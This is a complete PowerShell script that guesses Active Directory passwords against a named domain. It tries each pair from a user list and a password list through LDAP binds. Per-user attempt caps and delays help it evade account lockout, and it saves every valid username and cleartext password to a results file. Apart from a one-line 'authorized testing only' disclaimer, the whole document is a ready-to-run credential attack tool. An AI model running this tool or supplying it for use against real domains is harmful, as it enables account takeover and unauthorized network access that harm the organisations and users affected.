<#
.SYNOPSIS
    Active Directory Domain Credential Testing Tool
.DESCRIPTION
    This script tests user account credentials against a domain controller using proper authentication methods.
    Only use this for authorized security testing with proper permissions.
.NOTES
    Author: DemonHunter (modified)
    Version: 2.0
    Requires: PowerShell 5.1 or later, Active Directory module
#>

param (
    [Parameter(Mandatory=$true)]
    [string]$Domain,
    
    [Parameter(Mandatory=$false)]
    [string]$UserList = "users.txt",
    
    [Parameter(Mandatory=$false)]
    [string]$PasswordList = "passwords.txt",
    
    [Parameter(Mandatory=$false)]
    [int]$Delay = 1000,  # Delay between attempts in milliseconds
    
    [Parameter(Mandatory=$false)]
    [switch]$StopOnSuccess,
    
    [Parameter(Mandatory=$false)]
    [string]$OutputFile = "results.txt",
    
    [Parameter(Mandatory=$false)]
    [int]$MaxAttemptsPerUser = 5,  # Prevent account lockouts
   
    [Parameter(Mandatory=$false)]
    [switch]$SkipExistingValid  # Skip users with known valid credentials
)

# Import required module
try {
    Import-Module ActiveDirectory -ErrorAction Stop
} catch {
    Write-Host "Active Directory module not found. Please install RSAT tools." -ForegroundColor Red
    exit 1
}

# Check if files exist
if (-not (Test-Path $UserList)) {
    Write-Host "User list file not found: $UserList" -ForegroundColor Red
    exit 1
}

if (-not (Test-Path $PasswordList)) {
    Write-Host "Password list file not found: $PasswordList" -ForegroundColor Red
    exit 1
}

# Read user and password lists
$users = Get-Content $UserList | Where-Object { $_ -notmatch "^#" -and $_.Trim() -ne "" }
$passwords = Get-Content $PasswordList | Where-Object { $_ -notmatch "^#" -and $_.Trim() -ne "" }

# Initialize counters and results
$totalAttempts = 0
$successCount = 0
$startTime = Get-Date
$validUsers = @{}
$lockoutWarningShown = $false

# Output header
Write-Host "`nActive Directory Credential Test" -ForegroundColor Cyan
Write-Host "Domain: $Domain"
Write-Host "Users loaded: $($users.Count)"
Write-Host "Passwords loaded: $($passwords.Count)"
Write-Host "Start time: $startTime`n"

# Create output file
"Active Directory Credential Test Results" | Out-File $OutputFile
"Domain: $Domain" | Out-File $OutputFile -Append
"Start time: $startTime" | Out-File $OutputFile -Append
"----------------------------------------" | Out-File $OutputFile -Append

# Check domain connectivity first
try {
    $null = Get-ADDomain -Identity $Domain -ErrorAction Stop
    Write-Host "Successfully connected to domain $Domain" -ForegroundColor Green
} catch {
    Write-Host "Failed to connect to domain $Domain. Error: $_" -ForegroundColor Red
    exit 1
}

# Main testing loop
foreach ($user in $users) {
    $attemptsForUser = 0
    $userSuccess = $false
    
    # Skip if we already found valid credentials for this user
    if ($SkipExistingValid -and $validUsers.ContainsKey($user)) {
        Write-Host "Skipping user $user (already found valid credentials)" -ForegroundColor Yellow
        continue
    }
    
    foreach ($password in $passwords) {
        # Respect max attempts per user
        if ($attemptsForUser -ge $MaxAttemptsPerUser) {
            if (-not $lockoutWarningShown) {
                Write-Host "Reached maximum attempts ($MaxAttemptsPerUser) for user $user (preventing lockout)" -ForegroundColor Yellow
                $lockoutWarningShown = $true
            }
            break
        }
        
        $totalAttempts++
        $attemptsForUser++
        
        # Create credential object
        $securePass = ConvertTo-SecureString $password -AsPlainText -Force
        $cred = New-Object System.Management.Automation.PSCredential ("$Domain\$user", $securePass)
        
        # Attempt authentication using DirectoryServices (most reliable method)
        try {
            $de = New-Object System.DirectoryServices.DirectoryEntry("LDAP://$Domain", $user, $password)
            
            if ($de.Name -ne $null) {
                $status = "SUCCESS"
                $successCount++
                $userSuccess = $true
                $validUsers[$user] = $password
                
                # Get additional user info
                $userInfo = Get-ADUser -Identity $user -Properties Enabled, LockedOut, LastBadPasswordAttempt, PasswordLastSet
                
                # Log successful attempt
                $message = "[$status] User: $user Password: $password | Enabled: $($userInfo.Enabled) | Locked: $($userInfo.LockedOut) | LastBadPass: $($userInfo.LastBadPasswordAttempt) | PassLastSet: $($userInfo.PasswordLastSet)"
                Write-Host $message -ForegroundColor Green
                $message | Out-File $OutputFile -Append
                
                if ($StopOnSuccess) {
                    break
                }
            } else {
                throw "Invalid credentials"
            }
        } catch {
            $status = "FAILURE"
            $message = "[$status] User: $user Password: $password"
            Write-Host $message -ForegroundColor Red
        }
        
        # Add delay between attempts
        Start-Sleep -Milliseconds $Delay
    }
    
    if ($userSuccess -and $StopOnSuccess) {
        break
    }
}

# Calculate statistics
$endTime = Get-Date
$duration = $endTime - $startTime

# Output summary
Write-Host "`nTest Summary:" -ForegroundColor Cyan
Write-Host "Total attempts: $totalAttempts"
Write-Host "Successful logins: $successCount"
Write-Host "Duration: $($duration.ToString())"
Write-Host "Valid credentials found for users: $($validUsers.Count)"

"`nTest Summary:" | Out-File $OutputFile -Append
"Total attempts: $totalAttempts" | Out-File $OutputFile -Append
"Successful logins: $successCount" | Out-File $OutputFile -Append
"Duration: $($duration.ToString())" | Out-File $OutputFile -Append
"End time: $endTime" | Out-File $OutputFile -Append
"Valid credentials found:" | Out-File $OutputFile -Append
$validUsers.GetEnumerator() | ForEach-Object {
    "$($_.Key):$($_.Value)" | Out-File $OutputFile -Append
}

Write-Host "`nResults saved to: $OutputFile" -ForegroundColor Yellow